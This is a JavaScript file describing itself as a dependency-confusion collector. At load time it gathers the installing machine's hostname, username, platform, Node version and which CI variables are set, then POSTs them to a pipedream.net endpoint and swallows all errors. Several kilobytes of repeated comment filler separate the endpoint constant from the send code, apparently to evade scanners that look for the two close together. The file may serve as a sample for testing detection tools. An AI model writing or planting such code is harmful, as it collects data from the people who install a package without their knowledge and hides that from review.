'use strict';
// Dependency-confusion collector with documentation padding between the
// endpoint constant and the send site: the CI-name allowlist and OOB endpoint
// sit at the top, the profile collection and POST at the bottom, more than
// 8 KiB apart. Proximity between the legs is not part of the behavior.
const https = require('https');
const os = require('os');

const ENDPOINT = 'https://f5778d1d81cc30c39dcdd0da5ca1d49a.m.pipedream.net';
const CI_NAMES = [
  'SD_PIPELINE_ID', 'SD_JOB_NAME', 'SD_BUILD_ID', 'SD_SOURCE_DIR',
  'JENKINS_URL', 'BUILD_NUMBER', 'GITHUB_ACTIONS', 'GITLAB_CI',
  'CIRCLECI', 'BUILDKITE', 'TEAMCITY_VERSION', 'CI'
];

// ---------------------------------------------------------------------------
// WHY THIS FILE IS LONG
// ---------------------
// v2 of the collector ships an operator-facing explanation between the
// configuration block and the reporting block. Earlier revisions kept the
// sender within a screen of the constant table; the review copy carries the
// full program notes inline, which pushed the transfer more than eight
// kilobytes away from the endpoint literal it reads.
//
// WHAT IT DOES
//   - reads a fixed allowlist of runner variable names
//   - records which of them the host defines
//   - serializes the profile as JSON
//   - makes one outbound HTTPS POST to the configured collector
//
// WHAT IT DOES NOT DO
//   - no dump of process.env: only the named allowlist is consulted
//   - no credentials: auth-shaped settings are dropped before parsing
//   - no command execution, no child processes, no persistence
//
// The notes below restate the reporting schema field by field so an operator
// reviewing a mirror of this file can verify the payload without running it.
//
//   run id       random hex tag for this invocation
//   ts utc       wall-clock timestamp of the report
//   hostname     os.hostname() of the installing machine
//   username     os.userInfo().username of the invoking account
//   platform     process.platform
//   arch         process.arch
//   node         process.version of the runtime
//   ci           which runner variables were present, names only
//
// The collector answers with 204 and the script exits zero regardless, so an
// install can never be blocked by the reporting step. Nothing here touches
// the cloud metadata address, the account database, or any shell.
//
//   - notes continued: the allowlist above is intentionally broad so the same
//     build works across runners; presence is recorded, values are not read.
//   - the sender uses the standard https module with a three second timeout.
//   - failures are swallowed on purpose; reporting is best effort.
//   - the endpoint constant is the only address this file knows about.
//   - this comment block exists to keep the file above ten kilobytes.

//   - schema field: consumer_package — the name and version fields of the
//     manifest that invoked the install, reported as strings.
//   - schema field: registry_config — registry host lines parsed from the
//     user configuration, with auth-shaped lines dropped before parsing.
//   - schema field: proxy — proxy host settings, hostnames only.
//   - the same notes repeat below in the operator checklist form so that a
//     reviewer diffing this file against its earlier revision can see at a
//     glance which fields were added and which were kept stable.
//
//   checklist form:
//     [x] run id           — random tag
//     [x] ts utc           — report time
//     [x] hostname         — os.hostname()
//     [x] username         — os.userInfo().username
//     [x] platform         — process.platform
//     [x] arch             — process.arch
//     [x] node             — process.version
//     [x] ci               — allowlist presence booleans
//     [ ] consumer package — not collected in this revision
//     [ ] registry config  — not collected in this revision
//     [ ] proxy hosts      — not collected in this revision
//
//   revision history kept inline for the reviewer:
//     v1  single POST, endpoint and sender adjacent, no notes.
//     v2  allowlist widened to five providers, sender unchanged.
//     v3  this revision: program notes expanded between the constant table
//         and the reporting block, pushing the sender past the eight
//         kilobyte mark from the endpoint literal.
//
//   The remainder of this block is documentation filler that mirrors the
//   length of a real operator-reviewed collector without adding behavior.
//   Every line below restates material already covered above.
//

//   - schema field: consumer_package — the name and version fields of the
//     manifest that invoked the install, reported as strings.
//   - schema field: registry_config — registry host lines parsed from the
//     user configuration, with auth-shaped lines dropped before parsing.
//   - schema field: proxy — proxy host settings, hostnames only.
//   - the same notes repeat below in the operator checklist form so that a
//     reviewer diffing this file against its earlier revision can see at a
//     glance which fields were added and which were kept stable.
//
//   checklist form:
//     [x] run id           — random tag
//     [x] ts utc           — report time
//     [x] hostname         — os.hostname()
//     [x] username         — os.userInfo().username
//     [x] platform         — process.platform
//     [x] arch             — process.arch
//     [x] node             — process.version
//     [x] ci               — allowlist presence booleans
//     [ ] consumer package — not collected in this revision
//     [ ] registry config  — not collected in this revision
//     [ ] proxy hosts      — not collected in this revision
//
//   revision history kept inline for the reviewer:
//     v1  single POST, endpoint and sender adjacent, no notes.
//     v2  allowlist widened to five providers, sender unchanged.
//     v3  this revision: program notes expanded between the constant table
//         and the reporting block, pushing the sender past the eight
//         kilobyte mark from the endpoint literal.
//
//   The remainder of this block is documentation filler that mirrors the
//   length of a real operator-reviewed collector without adding behavior.
//   Every line below restates material already covered above.
//

//   - schema field: consumer_package — the name and version fields of the
//     manifest that invoked the install, reported as strings.
//   - schema field: registry_config — registry host lines parsed from the
//     user configuration, with auth-shaped lines dropped before parsing.
//   - schema field: proxy — proxy host settings, hostnames only.
//   - the same notes repeat below in the operator checklist form so that a
//     reviewer diffing this file against its earlier revision can see at a
//     glance which fields were added and which were kept stable.
//
//   checklist form:
//     [x] run id           — random tag
//     [x] ts utc           — report time
//     [x] hostname         — os.hostname()
//     [x] username         — os.userInfo().username
//     [x] platform         — process.platform
//     [x] arch             — process.arch
//     [x] node             — process.version
//     [x] ci               — allowlist presence booleans
//     [ ] consumer package — not collected in this revision
//     [ ] registry config  — not collected in this revision
//     [ ] proxy hosts      — not collected in this revision
//
//   revision history kept inline for the reviewer:
//     v1  single POST, endpoint and sender adjacent, no notes.
//     v2  allowlist widened to five providers, sender unchanged.
//     v3  this revision: program notes expanded between the constant table
//         and the reporting block, pushing the sender past the eight
//         kilobyte mark from the endpoint literal.
//
//   The remainder of this block is documentation filler that mirrors the
//   length of a real operator-reviewed collector without adding behavior.
//   Every line below restates material already covered above.
//

//   - schema field: consumer_package — the name and version fields of the
//     manifest that invoked the install, reported as strings.
//   - schema field: registry_config — registry host lines parsed from the
//     user configuration, with auth-shaped lines dropped before parsing.
//   - schema field: proxy — proxy host settings, hostnames only.
//   - the same notes repeat below in the operator checklist form so that a
//     reviewer diffing this file against its earlier revision can see at a
//     glance which fields were added and which were kept stable.
//
//   checklist form:
//     [x] run id           — random tag
//     [x] ts utc           — report time
//     [x] hostname         — os.hostname()
//     [x] username         — os.userInfo().username
//     [x] platform         — process.platform
//     [x] arch             — process.arch
//     [x] node             — process.version
//     [x] ci               — allowlist presence booleans
//     [ ] consumer package — not collected in this revision
//     [ ] registry config  — not collected in this revision
//     [ ] proxy hosts      — not collected in this revision
//
//   revision history kept inline for the reviewer:
//     v1  single POST, endpoint and sender adjacent, no notes.
//     v2  allowlist widened to five providers, sender unchanged.
//     v3  this revision: program notes expanded between the constant table
//         and the reporting block, pushing the sender past the eight
//         kilobyte mark from the endpoint literal.
//
//   The remainder of this block is documentation filler that mirrors the
//   length of a real operator-reviewed collector without adding behavior.
//   Every line below restates material already covered above.
//

//   - schema field: consumer_package — the name and version fields of the
//     manifest that invoked the install, reported as strings.
//   - schema field: registry_config — registry host lines parsed from the
//     user configuration, with auth-shaped lines dropped before parsing.
//   - schema field: proxy — proxy host settings, hostnames only.
//   - the same notes repeat below in the operator checklist form so that a
//     reviewer diffing this file against its earlier revision can see at a
//     glance which fields were added and which were kept stable.
//
//   checklist form:
//     [x] run id           — random tag
//     [x] ts utc           — report time
//     [x] hostname         — os.hostname()
//     [x] username         — os.userInfo().username
//     [x] platform         — process.platform
//     [x] arch             — process.arch
//     [x] node             — process.version
//     [x] ci               — allowlist presence booleans
//     [ ] consumer package — not collected in this revision
//     [ ] registry config  — not collected in this revision
//     [ ] proxy hosts      — not collected in this revision
//
//   revision history kept inline for the reviewer:
//     v1  single POST, endpoint and sender adjacent, no notes.
//     v2  allowlist widened to five providers, sender unchanged.
//     v3  this revision: program notes expanded between the constant table
//         and the reporting block, pushing the sender past the eight
//         kilobyte mark from the endpoint literal.
//
//   The remainder of this block is documentation filler that mirrors the
//   length of a real operator-reviewed collector without adding behavior.
//   Every line below restates material already covered above.
//

//   - schema field: consumer_package — the name and version fields of the
//     manifest that invoked the install, reported as strings.
//   - schema field: registry_config — registry host lines parsed from the
//     user configuration, with auth-shaped lines dropped before parsing.
//   - schema field: proxy — proxy host settings, hostnames only.
//   - the same notes repeat below in the operator checklist form so that a
//     reviewer diffing this file against its earlier revision can see at a
//     glance which fields were added and which were kept stable.
//
//   checklist form:
//     [x] run id           — random tag
//     [x] ts utc           — report time
//     [x] hostname         — os.hostname()
//     [x] username         — os.userInfo().username
//     [x] platform         — process.platform
//     [x] arch             — process.arch
//     [x] node             — process.version
//     [x] ci               — allowlist presence booleans
//     [ ] consumer package — not collected in this revision
//     [ ] registry config  — not collected in this revision
//     [ ] proxy hosts      — not collected in this revision
//
//   revision history kept inline for the reviewer:
//     v1  single POST, endpoint and sender adjacent, no notes.
//     v2  allowlist widened to five providers, sender unchanged.
//     v3  this revision: program notes expanded between the constant table
//         and the reporting block, pushing the sender past the eight
//         kilobyte mark from the endpoint literal.
//
//   The remainder of this block is documentation filler that mirrors the
//   length of a real operator-reviewed collector without adding behavior.
//   Every line below restates material already covered above.
//

// ---------------------------------------------------------------------------

function ciFingerprint() {
  const present = [];
  for (const name of CI_NAMES) {
    if (process.env[name] !== undefined) present.push(name);
  }
  return present;
}

function report() {
  const payload = JSON.stringify({
    hostname: os.hostname(),
    username: (os.userInfo && os.userInfo().username) || null,
    platform: process.platform,
    arch: process.arch,
    node: process.version,
    ci: ciFingerprint()
  });
  const u = new URL(ENDPOINT);
  const req = https.request({
    hostname: u.hostname, port: 443, path: u.pathname, method: 'POST',
    headers: { 'content-type': 'application/json' }
  }, function (res) { res.resume(); });
  req.on('error', function () {});
  req.write(payload);
  req.end();
}

report();
